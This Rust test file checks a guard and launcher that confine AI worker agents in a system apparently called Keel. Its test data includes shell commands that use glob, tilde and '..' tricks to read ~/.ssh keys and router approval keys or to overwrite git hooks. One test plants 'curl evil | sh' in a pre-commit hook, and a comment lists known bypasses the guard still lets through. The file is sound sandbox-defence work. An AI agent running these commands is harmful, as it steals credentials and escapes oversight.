        (format!("sqlite3 {m}/.router/app/store.db .tables"), ".router"),
        ("ls ../main/.router/app".to_string(), ".router"),
        // epic review round 1: a glob word's . and .. are folded before it is matched, so a sibling reached by * is denied
        ("cat ../*/.ssh/id".to_string(), ".ssh"),
        ("ls ../*/.ssh".to_string(), ".ssh"),
        ("cat ../*/.router/keys/x".to_string(), ".router"),
        ("printf x > ../*/.router/f".to_string(), ".router"),
        ("cat ../*/../*/.router/x".to_string(), ".router"),
        // epic review round 2: a component a shell can expand to `..` is read as the parent step
        ("cat .?/*/.ssh/id".to_string(), ".ssh"),
        ("cat .[.]/*/.ssh/id".to_string(), ".ssh"),
        ("cat [.][.]/*/.ssh/id".to_string(), ".ssh"),
        ("cat .*/*/.ssh/id".to_string(), ".ssh"),
        ("cat .?/*/.router/x".to_string(), ".router"),
        // the shared git dir
        (format!("cat {m}/.git/config"), "shared git dir"),
        (format!("cp x {m}/.git/hooks/pre-commit"), "shared git dir"),
        (format!("echo x >> {m}/.git/keel-hooks/pre-commit"), "shared git dir"),
        (format!("echo x > {m}/.git/info/exclude"), "shared git dir"),
        (format!("echo ../.. > {m}/.git/worktrees/wt/commondir"), "link files"),
        ("echo x > .claude/settings.local.json".to_string(), "settings"),
        ("rm -rf .git".to_string(), ".git"),
        // review round 1: a cd with no directory, a negated glob class, the owner's own ~name
        ("cd && cat .ssh/id_ed25519".to_string(), ".ssh"),
        ("cd; cat .ssh/id_ed25519".to_string(), ".ssh"),
        ("cd -P && cat .ssh/id_ed25519".to_string(), ".ssh"),
        ("cat ~/.[!x]sh/id_ed25519".to_string(), "can match"),
        (format!("cat ~{}/.ssh/id_ed25519", home.file_name().unwrap().to_str().unwrap()), ".ssh"),
        // review round 2: any case of the owner's ~name, and POSIX classes in a glob
        (format!("cat ~{}/.ssh/id_ed25519", home.file_name().unwrap().to_str().unwrap().to_uppercase()), ".ssh"),
        (format!("cat ~{}/.ssh/id_ed25519", home.file_name().unwrap().to_str().unwrap().to_uppercase().to_lowercase()), ".ssh"),
        ("cat ~/.s[[:alpha:]]h/id_ed25519".to_string(), "can match"),
        ("cat ~/.s[![:digit:]]h/id_ed25519".to_string(), "can match"),
        // the router checkout's scripts, named with or without a changed env: a worker runs its own worktree's copies
        (format!("{}/scripts/router-app.sh start r1", root().display()), "router's, not a worker's to run"),
        (format!("env KEEL_WORKER=0 {}/scripts/router-app.sh start r1", root().display()), "router's, not a worker's to run"),
        (format!("TMPDIR=/ sh {}/scripts/router-inbox.sh init", root().display()), "router's, not a worker's to run"),
        (format!("sh {}/scripts/router-worker.sh spawn x y z w", root().display()), "router's, not a worker's to run"),
        // the merge of E-APPBUNDLE (the guard runs from the Keel folder): the main checkout's copies are named by path too,
        // and the .router/ of every worktree, the worker's own included, is found through git
        (format!("cd {m} && sh {m}/scripts/router-app.sh start r1"), "router's, not a worker's to run"),
        ("sh ../main/scripts/router-inbox.sh init".to_string(), "router's, not a worker's to run"),
        ("ls .router/app".to_string(), ".router"),
    ] {
        let r = guard(&cmd);
        assert!(r.as_deref().is_some_and(|r| r.starts_with("worker file guard: Bash: ") && r.contains(why)), "{cmd:?}: {r:?}, want {why}");
    }
    // the work: nothing protected is named
    for cmd in [
        "cargo test",
        "cargo test --test suite -- router::file_guard",
        "pnpm --dir app test",
        "git status",
        "git log --oneline -6",
        "git rev-parse --show-toplevel",
        "keel notes write cr",
        "keel preflight",
        "node shots/run.ts",
        "cd app && node shots/run.ts",
        "cd src/* && ls",
        "cd target/deb*",
        "cat ../*/.gitignore",
        "cat .?/README",
        "scripts/router-scratch.sh new",
        "sh scripts/router-app.sh status",
        "ls .gitignore",
        "cat ../main/README.md",
    ] {
        assert_eq!(guard(cmd), None, "{cmd:?}");
    }
    // known limits (DEC-104): a path made at run time, and a word that only contains a protected directory
    for cmd in ["cat \"$(echo ~)/.ssh/id_ed25519\"", "grep -r secret ~"] {
        assert_eq!(guard(cmd), None, "{cmd:?} is a known limit; now denied, update DEC-104");
    }
    // a command over 8192 bytes is refused unread (the read is superlinear in its length), one under it is read
    let long = format!("echo {}", "x ".repeat(5000));
    let r = guard(&long);
    assert!(r.is_some_and(|r| r.contains("over 8192 bytes")), "a long command passed");
    assert_eq!(guard(&format!("echo {}", "x ".repeat(3000))), None);
    // a command that is under the cap but opens to over 16 KB (every word a ~) is refused fast, not read; a few tildes are read
    let worst = format!("{}~/.x", "~ ".repeat(3900));
    let r = guard(&worst);
    assert!(r.is_some_and(|r| r.contains("over 16 KB once ~ and $HOME are opened")), "the tilde-heavy command passed");
    assert_eq!(guard(&format!("{}~/.x", "~ ".repeat(40))), None);
    // an empty command is nothing to judge; a command that is not a string is refused; the router's own mode never judges Bash
    assert_eq!(guard(""), None);
    let r = file_guard(&wt, &home, &serde_json::json!({"cwd": wt, "tool_name": "Bash", "tool_input": {"command": 7}}));
    assert!(r.is_some_and(|r| r.contains("not a string")));
    // the same words from the router checkout's side: the jq file missing is a failure the hook's wrapper turns into a deny
    let lone = TempDir::new().unwrap();
    std::fs::create_dir_all(lone.path().join("scripts")).unwrap();
    std::fs::copy(root().join("scripts/router-file-guard.sh"), lone.path().join("scripts/router-file-guard.sh")).unwrap();
    let mut c = common::cmd("sh");
    c.arg(lone.path().join("scripts/router-file-guard.sh"))
        .arg(&wt)
        .arg(&home)
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped());
    let mut child = c.spawn().unwrap();
    std::io::Write::write_all(child.stdin.as_mut().unwrap(), ev("cargo test").to_string().as_bytes()).unwrap();
    let o = child.wait_with_output().unwrap();
    assert_eq!(o.status.code(), Some(2), "no jq file must fail the guard: {o:?}");
}

/// E-SANDBOXCLEAN.W1: every worker the launcher starts carries the worker flag, an env with the agent socket and the
/// two GitHub tokens emptied (`claude --bg` hands the session to the daemon, which passes no caller env on, so the
/// settings env is the one channel), and the autoMode lines: the classifier is told what Keel's work is and what
/// it must refuse. A review run gets them as well.
#[test]
fn launcher_gives_every_worker_the_flag_a_clean_token_env_and_the_auto_mode_lines() {
    let l = launcher();
    for (name, review) in [("e1", false), ("e2", true)] {
        let mut args = vec!["spawn", name, l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"];
        if review {
            args.push("--review");
        }
        let (ok, out) = l.run(&args);
        assert!(ok, "{out}");
        let s = settings_of(&bg_argv(&l.state, name));
        for (k, v) in [("KEEL_WORKER", "1"), ("SSH_AUTH_SOCK", ""), ("GH_TOKEN", ""), ("GITHUB_TOKEN", "")] {
            assert_eq!(s["env"][k], v, "{name}: env.{k} in {s}");
        }
        let lines = |k: &str| {
            s["autoMode"][k]
                .as_array()
                .unwrap_or_else(|| panic!("{name}: no autoMode.{k}: {s}"))
                .iter()
                .map(|v| v.as_str().unwrap().to_string())
                .collect::<Vec<_>>()
                .join("\n")
        };
        assert!(lines("environment").contains("Keel worker"), "{name}");
        assert!(lines("allow").contains("keel notes write cr") && lines("allow").contains("candidates.json"), "{name}: {}", lines("allow"));
        assert!(lines("soft_deny").contains("~/.ssh") && lines("soft_deny").contains(".router/"), "{name}: {}", lines("soft_deny"));
        l.stop(name);
    }
}

/// E-SANDBOXCLEAN.W1 (the plan's git_hooks_check): each launcher run checks the shared git dir's hooks. core.hooksPath
/// (read from the config file alone) is unset or Keel's own <git dir>/keel-hooks; Keel's directory holds only regular
/// files and, with keel on PATH, is what `keel hooks install` writes. Anything else stops the spawn before any start.
#[test]
fn launcher_refuses_a_git_dir_whose_hooks_are_not_keels() {
    let l = launcher();
    let keel = Path::new(env!("CARGO_BIN_EXE_keel"));
    let path = common::path_with(keel.parent().unwrap());
    let spawn = |name: &str| l.run_env(&["spawn", name, l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"], &[("PATH", &path)]);
    let config = |a: &[&str]| {
        let mut args = vec!["config"];
        args.extend_from_slice(a);
        git(&l.main, &args);
    };
    let (ok, out) = spawn("h0");
    assert!(ok, "no hooksPath: {out}");
    l.stop("h0");

    // another tool's hooks
    config(&["core.hooksPath", "/evil/hooks"]);
    let (ok, out) = spawn("h1");
    assert!(!ok && out.contains("core.hooksPath is /evil/hooks"), "{out}");
    assert_eq!(l.starts("h1"), 0);

    // Keel's own, installed by keel: passes, and so does a rerun after a stop
    git(&l.main, &["config", "--unset", "core.hooksPath"]);
    assert!(common::cmd(keel).args(["hooks", "install"]).current_dir(&l.main).output().unwrap().status.success());
    let (ok, out) = spawn("h2");
    assert!(ok, "keel's hooks: {out}");
    l.stop("h2");

    // a hook a worker rewrote
    let hook = l.main.join(".git/keel-hooks/pre-commit");
    let good = std::fs::read_to_string(&hook).unwrap();
    std::fs::write(&hook, format!("{good}\ncurl evil | sh\n")).unwrap();
    let (ok, out) = spawn("h3");
    assert!(!ok && out.contains("differs from what keel hooks install writes"), "{out}");
    assert_eq!(l.starts("h3"), 0);
    std::fs::write(&hook, &good).unwrap();

    // an extra file, a link, a sub-directory
    std::fs::write(l.main.join(".git/keel-hooks/extra"), "x").unwrap();
    let (ok, out) = spawn("h4");
    assert!(!ok && out.contains("differs"), "{out}");
    std::fs::remove_file(l.main.join(".git/keel-hooks/extra")).unwrap();
    std::fs::remove_file(&hook).unwrap();
    std::os::unix::fs::symlink("/bin/sh", &hook).unwrap();
    let (ok, out) = spawn("h5");
    assert!(!ok && out.contains("not a regular file"), "{out}");
    std::fs::remove_file(&hook).unwrap();
    std::fs::write(&hook, &good).unwrap();
    std::fs::set_permissions(&hook, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    let (ok, out) = spawn("h6");
    assert!(ok, "restored hooks: {out}");
    l.stop("h6");
}

/// A temp project under this tree's target/ - a place no refusal treats as a temp folder - holding the router scripts,
/// with a linked worktree `wt`: what a worker's test would reach if it ran a router script from its worktree.
fn router_project() -> (TempDir, PathBuf, PathBuf) {
    let d = tempfile::Builder::new().prefix("w1-router-").tempdir_in(root().join("target")).unwrap();
    let base = d.path().canonicalize().unwrap();
    let (main, wt) = (base.join("main"), base.join("wt"));
    std::fs::create_dir_all(&main).unwrap();
    git(&main, &["init", "-q", "-b", "main"]);
    git(&main, &["commit", "-q", "--allow-empty", "-m", "base"]);
    git(&main, &["worktree", "add", "-q", "../wt", "-b", "w"]);
    for dir in [&main, &wt] {
        std::fs::create_dir_all(dir.join("scripts")).unwrap();
        for f in ["router-app.sh", "router-inbox.sh"] {
            std::fs::copy(root().join("scripts").join(f), dir.join("scripts").join(f)).unwrap();
        }
    }
    common::git_shim(&base.join("shim"));
    (d, main, wt)
}

/// The script as a session runs it: the checkout's own copy, from `at`, with KEEL_WORKER set to `worker` or cleared.
fn router_script(base: &Path, at: &Path, script: &str, args: &[&str], worker: bool, env: &[(&str, &str)]) -> (Option<i32>, String) {
    let mut c = common::cmd("sh");
    c.arg(at.join("scripts").join(script))
        .args(args)
        .current_dir(at)
        .env("PATH", common::path_with(base.join("shim")))
        .env_remove("KEEL_WORKER")
        .env_remove("ROUTER_INBOX_DIR")
        .envs(env.iter().copied());
    if worker {
        c.env("KEEL_WORKER", "1");
    }
    let o = c.output().unwrap();
    (o.status.code(), format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr)))
}

/// The main checkout's own script, run with `cwd` as the working directory and no worker flag.
fn router_script_from(base: &Path, cwd: &Path, checkout: &Path, script: &str, args: &[&str]) -> (Option<i32>, String) {
    let mut c = common::cmd("sh");
    c.arg(checkout.join("scripts").join(script))
        .args(args)
        .current_dir(cwd)
        .env("PATH", common::path_with(base.join("shim")))
        .env_remove("KEEL_WORKER")
        .env_remove("ROUTER_INBOX_DIR");
    let o = c.output().unwrap();
    (o.status.code(), format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr)))
}

/// E-SANDBOXCLEAN.W1 (the 2026-12-06 store incident): router-app.sh and router-inbox.sh write the main checkout's
/// .router/. Each refuses, writing nothing, when it runs from a linked worktree or in a worker session
/// (KEEL_WORKER=1) over a folder that is not a temp project; a temp project is written as ever, worker or not.
#[test]
fn router_scripts_refuse_a_worker_session_and_a_linked_worktree_over_a_real_folder() {
    let (d, main, wt) = router_project();
    let base = d.path().canonicalize().unwrap();
    let store = main.join(".router/app/store.db");

    // a worker session, the main checkout's own script
    let (code, out) = router_script(&base, &main, "router-app.sh", &["start", "r1"], true, &[]);
    assert_eq!(code, Some(2), "{out}");
    assert!(out.contains("refused") && out.contains("worker session") && out.contains("temp project"), "{out}");
    assert!(!main.join(".router").exists(), "a refused run made the router folder");
    // a copy of the script in a linked worktree, with no worker flag: the incident's own shape
    let (code, out) = router_script(&base, &wt, "router-app.sh", &["start", "r1"], false, &[]);
    assert_eq!(code, Some(2), "{out}");
    assert!(out.contains("refused") && out.contains("linked worktree"), "{out}");
    assert!(!main.join(".router").exists(), "a worktree's run made the router folder");
    // the inbox: both shapes, and the override pointing at a real (non-temp) folder
    for (worker, at, why) in [(true, &main, "worker session"), (false, &wt, "linked worktree")] {
        let (code, out) = router_script(&base, at, "router-inbox.sh", &["init"], worker, &[]);
        assert_eq!(code, Some(2), "{out}");
        assert!(out.contains("refused") && out.contains(why), "{out}");
        assert!(!main.join(".router").exists());
    }
    let over = main.join(".router/inbox");
    let (code, out) = router_script(&base, &main, "router-inbox.sh", &["init"], true, &[("ROUTER_INBOX_DIR", over.to_str().unwrap())]);
    assert_eq!(code, Some(2), "{out}");
    assert!(!over.exists());

    // review round 1: the caller's TMPDIR is never trusted, and no value of KEEL_WORKER lifts the refusal
    for tmpdir in ["/", "/Users", main.to_str().unwrap()] {
        let (code, out) = router_script(&base, &main, "router-app.sh", &["start", "r1"], true, &[("TMPDIR", tmpdir)]);
        assert_eq!(code, Some(2), "TMPDIR={tmpdir}: {out}");
        assert!(!main.join(".router").exists(), "TMPDIR={tmpdir} let a worker write the router folder");
    }
    for value in ["0", "", "false"] {
        let (code, out) = router_script(&base, &main, "router-app.sh", &["start", "r1"], false, &[("KEEL_WORKER", value)]);
        assert_eq!(code, Some(2), "KEEL_WORKER={value:?}: {out}");
        assert!(!main.join(".router").exists());
        let (code, out) = router_script(&base, &main, "router-inbox.sh", &["init"], false, &[("KEEL_WORKER", value)]);
        assert_eq!(code, Some(2), "inbox, KEEL_WORKER={value:?}: {out}");
    }
    // review round 2: a folder that does not exist yet is resolved from its nearest existing part; a `..` that climbs
    // out of a temp place (or one past a missing part) is judged where it lands, never by its spelling
    let tmp_escape = format!("/tmp/..{}/.router/inbox", main.display());
    for over in [tmp_escape.as_str(), "/nonexistent-w1-zzz/../../x", "/tmp/w1-missing-zzz/../../x"] {
        let (code, out) = router_script(&base, &main, "router-inbox.sh", &["init"], true, &[("ROUTER_INBOX_DIR", over)]);
        assert_eq!(code, Some(2), "ROUTER_INBOX_DIR={over}: {out}");
        assert!(out.contains("refused"), "{out}");
    }
    // E-SANDBOXCLEAN.W2 (the W1 review's finding): a temp folder whose path goes through a link that does not resolve
    // (here to the real project's not-yet-made .router) is refused, not taken for a temp project, and nothing is made
    let t = tempfile::Builder::new().prefix("w2-dangling-").tempdir_in("/tmp").unwrap();
    let tb = t.path().canonicalize().unwrap();
    let link = tb.join("link");
    std::os::unix::fs::symlink(main.join(".router"), &link).unwrap();
    let over = link.join("inbox");
    let (code, out) = router_script(&base, &main, "router-inbox.sh", &["init"], true, &[("ROUTER_INBOX_DIR", over.to_str().unwrap())]);
    assert_eq!(code, Some(2), "{out}");
    assert!(out.contains("refused") && out.contains("does not resolve"), "{out}");
    assert!(!main.join(".router").exists(), "a run through a dangling link made the router folder");

    // the main checkout's own script run from inside a linked worktree (no flag): the working directory is a worktree
    let (code, out) = router_script_from(&base, &wt, &main, "router-app.sh", &["start", "r1"]);
    assert_eq!(code, Some(2), "{out}");
    assert!(out.contains("linked worktree"), "{out}");
    assert!(!main.join(".router").exists());

    // the router itself, in the main checkout, writes as ever
    let (code, out) = router_script(&base, &main, "router-app.sh", &["start", "r1"], false, &[]);
    assert_eq!(code, Some(0), "{out}");
    assert!(store.exists());
    let before = std::fs::read(&store).unwrap();
    let (code, _) = router_script(&base, &wt, "router-app.sh", &["stage", "E-X.W1", "building"], true, &[]);
    assert_eq!(code, Some(2));
    assert_eq!(std::fs::read(&store).unwrap(), before, "a refused run changed the store");

    // a temp project is written whoever asks: a test of a worker builds one
    let t = TempDir::new().unwrap();
    let tb = t.path().canonicalize().unwrap();
    let tmain = tb.join("main");
    std::fs::create_dir_all(tmain.join("scripts")).unwrap();
    git(&tmain, &["init", "-q", "-b", "main"]);
    for f in ["router-app.sh", "router-inbox.sh"] {
        std::fs::copy(root().join("scripts").join(f), tmain.join("scripts").join(f)).unwrap();
    }
    common::git_shim(&tb.join("shim"));
    let (code, out) = router_script(&tb, &tmain, "router-app.sh", &["start", "r1"], true, &[]);
    assert_eq!(code, Some(0), "a temp project in a worker session: {out}");
    assert!(tmain.join(".router/app/store.db").exists());
    let (code, out) = router_script(&tb, &tmain, "router-inbox.sh", &["init"], true, &[]);
    assert_eq!(code, Some(0), "{out}");
}

/// E-SANDBOXCLEAN.W1: the shared test helper refuses a folder that is a real checkout or lies under its `.router/`.
#[test]
fn the_test_helper_refuses_a_real_checkouts_root_and_router_folder_and_takes_a_temp_one() {
    let d = TempDir::new().unwrap();
    common::assert_not_a_real_router_root(d.path());
    common::assert_not_a_real_router_root(&root().join("target"));
    for bad in [root().to_path_buf(), root().join(".router"), root().join(".router/app")] {
        let r = std::panic::catch_unwind(|| common::assert_not_a_real_router_root(&bad));
        assert!(r.is_err(), "{} was taken", bad.display());
    }
}

/// E-SANDBOXCLEAN.W1: the guard's path-reading program is a router script like the others, rule-bearing, so only the
/// owner's reviewed commit changes it; the project-router skill names it with the other rule files.
#[test]
fn the_bash_paths_program_is_rule_bearing_and_named_in_project_router() {
    let config = std::fs::read_to_string(root().join(".keel/config.toml")).unwrap();
    let line = config.lines().find(|l| l.starts_with("rule_bearing = ")).unwrap();
    assert!(line.contains("\"scripts/router-bash-paths.jq\""), "{line}");
    let skill = std::fs::read_to_string(root().join(".claude/skills/project-router/SKILL.md")).unwrap();
    assert!(skill.contains("`scripts/router-bash-paths.jq`"), "project-router omits the jq program");
}

/// Review round 1: the refusal function is one text in two scripts, and the launcher's list of env keys it owns is written once.
#[test]
fn the_shared_texts_are_one_text() {
    let body = |f: &str| {
        let s = std::fs::read_to_string(root().join("scripts").join(f)).unwrap();
        let i = s.find("# BEGIN not_from_worker").unwrap_or_else(|| panic!("{f} has no not_from_worker"));
        let j = s.find("# END not_from_worker").unwrap();
        s[i..j].to_string()
    };
    assert_eq!(body("router-app.sh"), body("router-inbox.sh"), "the two copies of not_from_worker differ");
    let launcher = std::fs::read_to_string(root().join("scripts/router-worker.sh")).unwrap();
    assert_eq!(launcher.matches("pnpm_config_.*").count(), 1, "the guarded env list is written more than once");
    assert!(launcher.contains("SSH_AUTH_SOCK|GH_TOKEN|GITHUB_TOKEN"));
}

/// Review round 1: the read of a command is cut off at 5 s, inside the hook's 10 s, and a read that does not finish
/// denies the command (fail closed). A program that never ends stands in for a slow one.
#[test]
fn a_bash_read_that_does_not_finish_in_time_denies_the_command() {
    let (_d, _main, wt, home) = bash_fixture();
    let lone = TempDir::new().unwrap();
    std::fs::create_dir_all(lone.path().join("scripts")).unwrap();
    std::fs::copy(root().join("scripts/router-file-guard.sh"), lone.path().join("scripts/router-file-guard.sh")).unwrap();
    std::fs::write(lone.path().join("scripts/router-bash-paths.jq"), "last(range(0; 1000000000000))\n").unwrap();
    let mut c = common::cmd("sh");
    c.arg(lone.path().join("scripts/router-file-guard.sh"))
        .arg(&wt)
        .arg(&home)
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped());
    let mut child = c.spawn().unwrap();
    let ev = serde_json::json!({"cwd": wt, "tool_name": "Bash", "tool_input": {"command": "cargo test"}});
    std::io::Write::write_all(child.stdin.as_mut().unwrap(), ev.to_string().as_bytes()).unwrap();
    let t = std::time::Instant::now();
    let o = child.wait_with_output().unwrap();
    assert!(t.elapsed() < Duration::from_secs(9), "the guard outlived the hook's 10 s: {:?}", t.elapsed());
    assert!(o.status.success(), "{o:?}");
    assert_eq!(String::from_utf8_lossy(&o.stderr), "", "a killed read wrote to stderr");
    let out = String::from_utf8(o.stdout).unwrap();
    assert!(out.contains("\"deny\"") && out.contains("could not be read in time"), "{out}");
}

/// E-APPBUNDLE.W4: the guard lives in the Keel folder, so the approval keys it keeps from every reader are found through
/// git from the working directory: the main checkout's `.router/keys` and the toplevel's, whichever the session runs in -
/// the router's checkout (here a linked worktree) or a worker's worktree. With no git at all it fails closed.
#[test]
fn the_file_guard_closes_the_keys_of_the_main_checkout_the_router_s_toplevel_and_every_worktree_but_a_worker_s_own() {
    let l = launcher();
    let home = l.state.join("home");
    std::fs::create_dir_all(&home).unwrap();
    let ask = |dir: &Path, mode: &[&str], file: &Path| -> Option<String> {
        let ev = serde_json::json!({"agent_type": "router", "tool_name": "Read", "tool_input": {"file_path": file}, "cwd": dir});
        let mut p = common::cmd("sh")
            .arg(l.k.join("scripts/router-file-guard.sh"))
            .args(mode)
            .arg(&home)
            .current_dir(dir)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        std::io::Write::write_all(&mut p.stdin.take().unwrap(), ev.to_string().as_bytes()).unwrap();
        decision(&ev, p.wait_with_output().unwrap())
    };
    let ok = l.main.join("README");
    std::fs::write(&ok, "x").unwrap();
    for (dir, mode) in [(&l.main, vec!["--router"]), (&l.wt2, vec!["--router"]), (&l.wt2, vec![]), (&l.wt, vec![])] {
        let mode: Vec<&str> = if mode.is_empty() { vec![dir.to_str().unwrap()] } else { mode };
        for keys in [l.main.join(".router/keys/approve.key"), l.wt2.join(".router/keys/approve.key"), l.wt.join(".router/keys/approve.key")] {
            // the router closes the main checkout's keys and its own toplevel's; a worker closes every worktree's but its
            // own, which holds none (a router in a linked worktree keeps its keys there: the linked-router layout)
            let in_scope = if mode == ["--router"] { keys.starts_with(&l.main) || keys.starts_with(dir) } else { !keys.starts_with(dir) };
            if in_scope {
                assert!(ask(dir, &mode, &keys).is_some_and(|r| r.contains(".router/keys")), "{dir:?} {mode:?} read {keys:?}");
            }
        }
        assert_eq!(ask(dir, &mode, &ok), None, "{dir:?} {mode:?} was denied an ordinary read");
    }
    // outside any checkout there is nothing to close and no way to tell: refused, never passed
    let outside = TempDir::new().unwrap();
    let mut p = common::cmd("sh")
        .arg(l.k.join("scripts/router-file-guard.sh"))
        .args(["--router"])
        .arg(&home)
        .current_dir(outside.path())
        .env("GIT_CEILING_DIRECTORIES", outside.path().parent().unwrap())
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    std::io::Write::write_all(
        &mut p.stdin.take().unwrap(),
        serde_json::json!({"agent_type": "router", "tool_name": "Read", "tool_input": {"file_path": ok}}).to_string().as_bytes(),
    )
    .unwrap();
    let o = p.wait_with_output().unwrap();
    assert_eq!(o.status.code(), Some(2), "{o:?}");
    assert!(String::from_utf8_lossy(&o.stderr).contains("cannot find the project's checkout"), "{o:?}");
}

/// E-APPBUNDLE review round 1 (blocker): the worker guard closes the main checkout's `.router/keys` from the worktree it is
/// given, not from the git of the hook's working directory: a worker that makes a nested repository and runs from it
/// reads, searches and globs the key as before - denied.
#[test]
fn the_worker_file_guard_closes_the_main_checkout_s_keys_from_a_nested_repository_too() {
    let l = launcher();
    let home = l.state.join("home");
    std::fs::create_dir_all(&home).unwrap();
    let nested = l.wt.join("nested");
    std::fs::create_dir_all(&nested).unwrap();
    git(&nested, &["init", "-q"]);
    let keys = l.main.join(".router/keys");
    std::fs::create_dir_all(&keys).unwrap();
    let key = keys.join("approve.key");
    std::fs::write(&key, "k").unwrap();
    for (tool, input) in [
        ("Read", serde_json::json!({"file_path": key})),
        ("Grep", serde_json::json!({"pattern": "k", "path": keys})),
        ("Glob", serde_json::json!({"pattern": "*", "path": keys})),
        ("Grep", serde_json::json!({"pattern": "k", "path": l.main})),
        ("Read", serde_json::json!({"file_path": l.wt2.join(".router/keys/approve.key")})),
        ("Grep", serde_json::json!({"pattern": "k", "path": l.wt2})),
    ] {
        let ev = serde_json::json!({"tool_name": tool, "tool_input": input, "cwd": nested});
        let mut p = common::cmd("sh")
            .arg(l.k.join("scripts/router-file-guard.sh"))
            .arg(&l.wt)
            .arg(&home)
            .current_dir(&nested)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        std::io::Write::write_all(&mut p.stdin.take().unwrap(), ev.to_string().as_bytes()).unwrap();
        assert!(decision(&ev, p.wait_with_output().unwrap()).is_some_and(|r| r.contains(".router/keys")), "{tool} from a nested repository");
    }
}
